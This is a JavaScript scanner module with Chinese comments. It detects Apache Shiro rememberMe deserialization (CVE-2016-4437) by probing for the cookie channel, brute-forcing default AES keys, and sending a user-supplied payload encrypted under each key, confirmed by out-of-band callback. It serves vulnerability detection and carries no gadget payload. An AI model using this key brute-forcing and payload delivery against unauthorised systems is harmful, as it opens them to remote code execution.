// detectors/shiro.js —— Shiro-550（CVE-2016-4437）rememberMe 反序列化 / 默认 AES 密钥
//
// 参照 ShiroAttack2 之类的 Shiro 利用工具的检测逻辑，拆成三步：
//
//   ① 通道：注入随机 rememberMe 密文 → 响应回写 Set-Cookie: rememberMe=deleteMe
//      ⇒ 该路径确实进过 Shiro 的 rememberMe「解密 + 反序列化」分支（Shiro ≤ 1.2.4 的 RCE 前置条件）。
//      主路径未命中时换 / 与 /login 再试一次（Shiro 过滤器常挂在登录路径）。
//
//   ② 默认密钥「快速校验」（配置页开关 fastKeyCheck，默认关；不需要回连平台）
//      原理：Shiro 对「AES 解密失败」和「反序列化失败」都回 deleteMe，唯独「解密成功 + 反序列化成功」不回。
//      于是把「空 SimplePrincipalCollection 序列化体」（lib/jser.js 拼装）用候选 key 加密后发出：
//      响应里没有 deleteMe ⇒ 这个 key 是对的。
//      为防止「服务器压根不回 deleteMe」造成误报，命中要过两道对照：
//        对照 A：同一 key 加密「类名坏掉的序列化体」→ 必须回 deleteMe（证明判定真正受密钥支配）
//        对照 B：命中探针重复 2 次仍不回 deleteMe（排除单次抖动 / 负载均衡）
//      两道都过 = 已确认；只过 B = 疑似。
//
//   ③ 回连确认（配置了 payload + 回连域名 + 回连接口时）：
//      批量把 payload 用每个候选 key 加密发出 → 最后统一轮询回连接口（不再每个 key 轮询一次）→
//      出现新记录后用「二分批次」定位具体命中的 key（依据回连平台记录条数的增量）。
//
// 注意：② 依赖内置序列化体与目标端的 Shiro 版本类定义一致（serialVersionUID 匹配），
//       不一致时只会漏报不会误报（坏体对照 + 复测会拦住误报）。沙箱内无 JVM，无法做 Java 侧回归，
//       插件自检会打印该序列化体的字节数与 hex 供核对。

import { encryptRememberMe, randomCookieValue, loadKeys, toBytes } from "../lib/shiro.js";
import { cookieWith } from "../lib/http.js";
import { emptyPrincipalsBlob, brokenBlob } from "../lib/jser.js";

export const meta = {
  id: "shiro",
  name: "Shiro rememberMe 反序列化 / 默认密钥",
  order: 20,
  tech: "Shiro",
  techId: "shiro",
  summary: "注入 Cookie: rememberMe → 通道判定 → 默认密钥快速校验 / 回连确认",
};

export function applicable() {
  return { ok: true, reason: "任意报文均可探测（沿原路径注入 Cookie: rememberMe）" };
}

// 通道探测的候选位置：先原路径，不行再试 / 与 /login
const CHANNELS = [
  { path: null, query: null, label: "原始路径" },
  { path: "/", query: "", label: "/" },
  { path: "/login", query: "", label: "/login" },
];

function hasDeleteMe(r) {
  return /rememberme=deleteme/i.test(String((r && r.setCookieText) || "") + "\n" + String((r && r.headersText) || ""));
}

// 在保留原 Cookie 的前提下替换 rememberMe，并沿用命中的那个通道路径
function cookiePatch(target, ch, value) {
  const p = { headers: { Cookie: cookieWith(target, "rememberMe", value) } };
  if (ch && ch.path !== null) {
    p.path = ch.path;
    p.query = ch.query;
  }
  return p;
}

async function probeChannel(env) {
  const tried = [];
  for (let i = 0; i < CHANNELS.length; i++) {
    const cand = CHANNELS[i];
    const probe = randomCookieValue();
    const r = await env.send(cookiePatch(env.target, cand, probe));
    if (!r.ok) {
      tried.push(cand.label + " → " + (r.error || "HTTP " + r.status));
      continue;
    }
    if (hasDeleteMe(r)) return { hit: true, ch: cand, res: r, probe: probe, tried: tried };
    tried.push(cand.label + " → 无 deleteMe");
  }
  return { hit: false, ch: null, res: null, probe: "", tried: tried };
}

// ── ② 默认密钥快速校验 ─────────────────────────────────────────
async function fastKeyCheck(env, keys, ch, cfg, notes) {
  const blob = emptyPrincipalsBlob();
  const gap = Math.max(0, Math.min(Number((cfg && cfg.keyDelayMs) || 0), 200));
  let bad = null;
  try {
    bad = brokenBlob();
  } catch (e) {
    bad = null;
  }
  let tried = 0;
  for (let i = 0; i < keys.length; i++) {
    if (env.cancelled()) {
      notes.push("任务已取消，快速密钥校验中断（已试 " + tried + " / " + keys.length + " 条）");
      break;
    }
    const key = keys[i];
    let ct = "";
    try {
      ct = encryptRememberMe(key, blob);
    } catch (e) {
      continue;
    }
    tried++;
    env.progress(5 + Math.floor((i * 50) / Math.max(1, keys.length)), 100, "快速校验密钥 " + tried + " / " + keys.length);
    const r = await env.send(cookiePatch(env.target, ch, ct));
    if (gap > 0) await sleepSafe(gap);
    if (!r.ok || hasDeleteMe(r)) continue;

    // 候选命中 → 对照 B：复测两次
    env.log("密钥 #" + tried + " 未回 deleteMe（" + key + "），进入对照验证");
    let stable = true;
    for (let n = 0; n < 2; n++) {
      const rr = await env.send(cookiePatch(env.target, ch, ct));
      if (!rr.ok || hasDeleteMe(rr)) {
        stable = false;
        break;
      }
    }
    if (!stable) {
      notes.push("密钥 #" + tried + " 首轮无 deleteMe 但复测不一致（疑似抖动 / 负载均衡），不计命中");
      continue;
    }

    // 对照 A：同一 key 加密「坏序列化体」，必须回 deleteMe
    let badCt = "";
    try {
      badCt = encryptRememberMe(key, bad);
    } catch (e) {
      badCt = "";
    }
    if (!badCt) return { key: key, tried: tried, confirmed: false };
    const rc = await env.send(cookiePatch(env.target, ch, badCt));
    if (!rc.ok || !hasDeleteMe(rc)) {
      notes.push("对照失败：同一 key 加密坏序列化体后也未回 deleteMe（该路径未按密钥判定），不计命中");
      continue;
    }
    return { key: key, tried: tried, confirmed: true };
  }
  return { key: "", tried: tried, confirmed: false };
}

// ── ③ 回连确认：批量发包 + 统一轮询 + 二分定位 ─────────────────
async function callbackCount(cfg) {
  const dom = String(cfg.callbackDomain || "").toLowerCase();
  const tpl = String(cfg.callbackApi || "");
  if (!dom || !tpl) return -1;
  const url = tpl.indexOf("{domain}") >= 0 ? tpl.split("{domain}").join(encodeURIComponent(cfg.callbackDomain)) : tpl;
  let text = "";
  try {
    const res = await floatsuite.http.tryGet(url, {
      proxy: "direct",
      timeoutMs: 8000,
      followRedirects: true,
      retries: 0,
      throwOnError: false,
      recordToHistory: false,
    });
    text = res && res.body !== null && res.body !== undefined ? String(res.body) : "";
  } catch (e) {
    return -1;
  }
  if (!text) return -1;
  const low = text.toLowerCase();
  let n = 0;
  let from = 0;
  while (true) {
    const at = low.indexOf(dom, from);
    if (at < 0) break;
    n++;
    from = at + dom.length;
  }
  return n;
}

function isIncrease(base, cur) {
  if (cur < 0) return false;
  if (base < 0) return cur > 0;
  return cur > base;
}

async function pollIncrease(cfg, base, timeoutMs, cancelled) {
  const deadline = Date.now() + timeoutMs;
  let cur = await callbackCount(cfg);
  while (!isIncrease(base, cur) && Date.now() < deadline) {
    if (cancelled && cancelled()) return cur;
    await sleepSafe(2000);
    cur = await callbackCount(cfg);
  }
  return cur;
}

async function narrowKey(env, suspects, ch, payloadBytes, cfg) {
  let cur = suspects.slice();
  while (cur.length > 1) {
    if (env.cancelled()) return "";
    const half = cur.slice(0, Math.ceil(cur.length / 2));
    const base = await callbackCount(cfg);
    for (let i = 0; i < half.length; i++) {
      let ct = "";
      try {
        ct = encryptRememberMe(half[i], payloadBytes);
      } catch (e) {
        continue;
      }
      await env.send(cookiePatch(env.target, ch, ct));
      await sleepSafe(150);
    }
    const got = await pollIncrease(cfg, base, 12000, env.cancelled);
    if (isIncrease(base, got)) cur = half;
    else cur = cur.slice(half.length);
    env.log("定位中：候选 " + cur.length + " 条");
  }
  return cur.length === 1 ? cur[0] : "";
}

async function callbackFlow(env, keys, ch, cfg, notes) {
  let payloadBytes = new Uint8Array(0);
  try {
    payloadBytes = toBytes(floatsuite.encoding.base64Decode(cfg.payloadB64));
  } catch (e) {
    payloadBytes = new Uint8Array(0);
  }
  if (!payloadBytes.length) {
    notes.push("payload Base64 解码失败（为空），已跳过回连确认");
    return { key: "" };
  }
  if (!keys.length) {
    notes.push("候选密钥列表为空，已跳过回连确认");
    return { key: "" };
  }

  const base = await callbackCount(cfg);
  const sent = [];
  const gap = Math.max(0, Math.min(Number(cfg.keyDelayMs) || 0, 300));
  env.log("批量发包：" + keys.length + " 条候选密钥（回连基线记录 " + (base < 0 ? "未知" : base + " 条") + "）");
  for (let i = 0; i < keys.length; i++) {
    if (env.cancelled()) {
      notes.push("任务已取消，回连确认中断（已发 " + sent.length + " 条）");
      break;
    }
    let ct = "";
    try {
      ct = encryptRememberMe(keys[i], payloadBytes);
    } catch (e) {
      continue;
    }
    const r = await env.send(cookiePatch(env.target, ch, ct));
    if (!r.ok) env.log("密钥 #" + (i + 1) + " 发包失败：" + (r.error || "HTTP " + r.status));
    sent.push(keys[i]);
    env.progress(55 + Math.floor((i * 25) / Math.max(1, keys.length)), 100, "回连判定 · 已发 " + sent.length + " / " + keys.length);
    if (gap > 0) await sleepSafe(gap);
  }
  if (!sent.length) return { key: "" };

  // DNS / HTTP 回连有落地延迟，给 20 秒窗口，只轮询「新增记录」
  const cur = await pollIncrease(cfg, base, 20000, env.cancelled);
  if (!isIncrease(base, cur)) {
    notes.push("回连判定未命中：本批 " + sent.length + " 条密钥发包后，回连平台（" + cfg.callbackDomain + "）无新增记录");
    return { key: "" };
  }
  env.log("回连平台出现新记录，开始二分定位命中的密钥");
  const key = await narrowKey(env, sent, ch, payloadBytes, cfg);
  if (!key) {
    notes.push("回连已命中（本批 " + sent.length + " 条之一），但未能定位到具体密钥（回连平台可能不支持增量计数）");
  }
  return { key: key };
}

async function sleepSafe(ms) {
  try {
    await floatsuite.sleep(Math.max(0, Number(ms) || 0));
  } catch (e) {}
}

// ── 主流程 ────────────────────────────────────────────────────
export async function run(env) {
  const t = env.target;
  const cfg = env.cfg || {};
  const findings = [];
  const notes = [];

  const keys = loadKeys(cfg.extraKeys);
  const fastOn = cfg.fastKeyCheck === true;
  const cbReady = !!(cfg.payloadB64 && cfg.callbackDomain && cfg.callbackApi);

  // ── ① rememberMe 通道存在性 ──────────────────────────────────
  env.progress(1, 100, "rememberMe 通道探测");
  const ch = await probeChannel(env);
  if (!ch.hit) {
    notes.push(
      "rememberMe 通道未命中（" +
        ch.tried.join("；") +
        "）—— 该路径未经过 Shiro rememberMe 处理，或 Shiro 版本已修复 / 未启用 rememberMe"
    );
    return { findings, notes };
  }

  findings.push({
    detector: meta.id,
    detectorName: meta.name,
    severity: "medium",
    confidence: "confirmed",
    title: "Shiro rememberMe 反序列化通道存在",
    detail:
      "向 " +
      (ch.ch.path === null ? t.method + " " + t.url : t.method + " " + ch.ch.label) +
      " 注入随机 rememberMe 密文后，响应回写 Set-Cookie: rememberMe=deleteMe，" +
      "说明该路径会解密并反序列化 rememberMe Cookie（Shiro ≤ 1.2.4 + 默认密钥即可 RCE）。",
    evidence:
      "通道：" +
      ch.ch.label +
      "\n请求 Cookie: rememberMe=" +
      ch.probe +
      "\n响应 Set-Cookie: " +
      String(ch.res.setCookieText || "").slice(0, 300),
  });

  let knownKey = "";

  // ── ② 默认密钥快速校验 ──────────────────────────────────────
  if (fastOn) {
    if (!keys.length) {
      notes.push("候选密钥列表为空，已跳过快速校验");
    } else {
      env.log("默认密钥快速校验开始：候选 " + keys.length + " 条（不需要回连）");
      const fr = await fastKeyCheck(env, keys, ch.ch, cfg, notes);
      if (fr.key) {
        knownKey = fr.key;
        findings.push({
          detector: meta.id,
          detectorName: meta.name,
          severity: "critical",
          confidence: fr.confirmed ? "confirmed" : "suspected",
          title: "Shiro 默认密钥可用（rememberMe 反序列化 → RCE）",
          detail:
            "命中默认 AES 密钥 " +
            fr.key +
            "：用该密钥加密空 SimplePrincipalCollection 后，目标成功解密并反序列化（响应未再回写 deleteMe）。" +
            "该密钥即 Shiro 的 rememberMe 加解密密钥，换成反序列化 gadget 即可命令执行。",
          evidence:
            "命中密钥：" + fr.key + "\n判定方式：快速校验（无 deleteMe）" +
            (fr.confirmed ? " + 坏序列化体对照（回 deleteMe）" : "（未过对照，标记疑似）") +
            "\n已试密钥：" + fr.tried + " / " + keys.length,
        });
      } else {
        notes.push("快速密钥校验：已试 " + fr.tried + " 条默认密钥，无命中");
      }
    }
  } else {
    notes.push("默认密钥快速校验未开启（配置页「默认密钥快速校验」开关）：开启后每个 key 一次请求即可判定，无需回连平台");
  }

  // ── ③ 回连确认 ──────────────────────────────────────────────
  if (!cbReady) {
    notes.push("回连确认未配置（payload / 回连域名 / 回连接口），已跳过回连判定");
    env.progress(100, 100, "Shiro 检测完成");
    return { findings, notes };
  }

  env.log("回连确认开始：候选 " + keys.length + " 条，回连域名 " + cfg.callbackDomain);
  const cr = await callbackFlow(env, keys, ch.ch, cfg, notes);
  if (cr.key) {
    if (cr.key === knownKey) {
      // 快速校验已命中同一条密钥，这里只是把结论升级为已确认
      for (let i = 0; i < findings.length; i++) {
        if (findings[i].title.indexOf("默认密钥可用") >= 0) {
          findings[i].confidence = "confirmed";
          findings[i].evidence += "\n回连确认：命中同一密钥，回连平台有记录（" + cfg.callbackDomain + "）";
        }
      }
    } else {
      knownKey = cr.key;
      findings.push({
        detector: meta.id,
        detectorName: meta.name,
        severity: "critical",
        confidence: "confirmed",
        title: "Shiro 默认密钥可用（rememberMe 反序列化 → RCE）",
        detail:
          "命中默认 AES 密钥 " +
          cr.key +
          "：用其加密 payload 后目标成功反序列化并触发回连（" +
          cfg.callbackDomain +
          "）。填真实 gadget payload 即可命令执行。",
        evidence: "命中密钥：" + cr.key + "\n回连域名：" + cfg.callbackDomain + "\n判定方式：回连确认（批量发包 + 增量定位）",
      });
    }
  } else if (knownKey) {
    notes.push("回连确认未发现新增记录（已由快速校验命中密钥 " + knownKey + "）");
  }

  env.progress(100, 100, "Shiro 检测完成");
  return { findings, notes };
}
